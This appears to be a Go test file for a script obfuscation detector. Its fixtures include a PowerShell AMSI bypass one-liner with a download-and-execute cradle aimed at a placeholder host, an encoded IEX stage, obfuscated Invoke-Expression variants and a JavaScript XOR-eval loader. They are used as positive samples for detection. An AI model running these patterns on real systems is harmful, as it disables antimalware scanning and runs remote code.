package scriptscan

import (
	"context"
	"encoding/base64"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func b64(n int) string {
	b := make([]byte, n)
	for i := range b {
		b[i] = byte(i*131 + 17)
	}
	return base64.StdEncoding.EncodeToString(b)
}

// Shapes of real obfuscation (Invoke-Obfuscation, JS packers, the classic
// AMSI bypass one-liners), written here as harmless strings.
var obfuscated = map[string]string{
	"amsi reflection bypass": `$a=[Ref].Assembly.GetType('System.Management.Automation.Amsi'+'Utils');` +
		`$f=$a.GetField('amsiInit'+'Failed','NonPublic,Static');$f.SetValue($null,$true);` +
		`IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')`,
	"compressed base64 stage": `$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String("` + b64(600) + `"));` +
		`IEX (New-Object IO.StreamReader(New-Object IO.Compression.DeflateStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()`,
	// Invoke-Obfuscation puts ticks only before letters they do not escape
	"char codes and backticks": strings.Repeat("[char]0x49+[char]0x45+[char]0x58+", 8) +
		"; Invo`ke-Ex`pres`sion (New-Obje`ct Net.WebC`lient).DownloadString('h')",
	"format reordering": `& ("{4}{2}{0}{3}{1}{5}{6}{7}{8}" -f 'ke-','r','o','Exp','Inv','e','s','s','ion') ` +
		`("{0}{1}{2}{3}{4}{5}{6}{7}{8}" -f 'w','r','i','t','e','-','h','o','st') ; iex $x; ` +
		`$a=('Ne'+'w-O'+'bje'+'ct'); $b=('Ne'+'t.W'+'ebC'+'lient'); $c=('Dow'+'nlo'+'adS'+'tring')`,
	"js charcode xor": `var k=7,o='';for(var i=0;i<s.length;i++){o+=String.fromCharCode(s.charCodeAt(i)^k)};` +
		strings.Repeat(`String.fromCharCode(104)+`, 22) + `eval(o);` + `s.charCodeAt(1)^k; s.charCodeAt(2)^k;`,
}

func TestObfuscatedScriptsScoreHigh(t *testing.T) {
	for name, src := range obfuscated {
		score, reasons := ObfuscationScore([]byte(src))
		if score < ObfuscationThreshold || len(reasons) < 2 {
			t.Errorf("%s: score %.2f reasons %v", name, score, reasons)
		}
	}
}

func TestPlainScriptsScoreLow(t *testing.T) {
	plain := map[string]string{
		"admin": `Get-Service | Where-Object {$_.Status -eq 'Running'} | Select-Object Name, DisplayName |
Export-Csv -Path C:\Reports\services.csv -NoTypeInformation
$cred = Get-Credential
Invoke-Command -ComputerName srv01 -Credential $cred -ScriptBlock { Restart-Service Spooler }`,
		"installer with iex": `Set-ExecutionPolicy Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))`,
		"signed module":      "function Get-X { param($a) $a }\r\n# SIG # Begin signature block\r\n# " + b64(3000) + "\r\n# SIG # End signature block\r\n",
		"bash":               "#!/bin/bash\nset -euo pipefail\nfor f in /var/log/*.log; do gzip -9 \"$f\"; done\necho done\n",
		"format strings":     `"{0} of {1}" -f $i, $n; "{0:N2}" -f $x`,
	}
	for name, src := range plain {
		if score, reasons := ObfuscationScore([]byte(src)); score >= ObfuscationThreshold {
			t.Errorf("%s: score %.2f reasons %v", name, score, reasons)
		}
	}
}

// TestObfuscationSurvey scores every script under SCRIPT_SURVEY_DIRS
// (comma separated; e.g. the PowerShell module folders, node_modules, a
// Python install) and lists what crosses the threshold: the false positives
// of the weights on known-good scripts.
func TestObfuscationSurvey(t *testing.T) {
	dirs := os.Getenv("SCRIPT_SURVEY_DIRS")
	if dirs == "" {
		t.Skip("set SCRIPT_SURVEY_DIRS")
	}
	exts := map[string]bool{".ps1": true, ".psm1": true, ".psd1": true, ".js": true, ".vbs": true, ".py": true, ".sh": true, ".bat": true, ".cmd": true}
	total, flagged := 0, 0
	for _, dir := range strings.Split(dirs, ",") {
		filepath.WalkDir(dir, func(p string, d fs.DirEntry, err error) error {
			if err != nil || d.IsDir() || !exts[strings.ToLower(filepath.Ext(p))] {
				return nil
			}
			b, err := os.ReadFile(p)
			if err != nil || len(b) > maxScript {
				return nil
			}
			total++
			if score, reasons := ObfuscationScore(b); score >= ObfuscationThreshold && len(reasons) >= 2 {
				flagged++
				t.Logf("%.2f %s %v", score, p, reasons)
			}
			return nil
		})
	}
	t.Logf("%d scripts, %d over the threshold (%.3f%%)", total, flagged, 100*float64(flagged)/float64(max(total, 1)))
}

// A script no rule matches but that is obfuscated: reported at medium with
// its score and traits, never stopped, even in block mode.
func TestScanReportsObfuscationWithoutStopping(t *testing.T) {
	var o out
	killed := 0
	s := &Scanner{Yara: builtinYara(t), Push: o.push, Action: func() string { return "block" },
		Kill: func(uint32) error { killed++; return nil }}
	s.scan(context.Background(), Script{PID: 77, Image: "powershell.exe", App: "PowerShell",
		Content: []byte(obfuscated["char codes and backticks"])})
	lines := o.all()
	if len(lines) != 1 || killed != 0 {
		t.Fatalf("lines %q killed %d", lines, killed)
	}
	for _, want := range []string{"action=detected severity=medium", `rules="heuristic/obfuscation"`, " score=0.", `reasons="`} {
		if !strings.Contains(lines[0], want) {
			t.Fatalf("line %s\nwant ...%s...", lines[0], want)
		}
	}
}
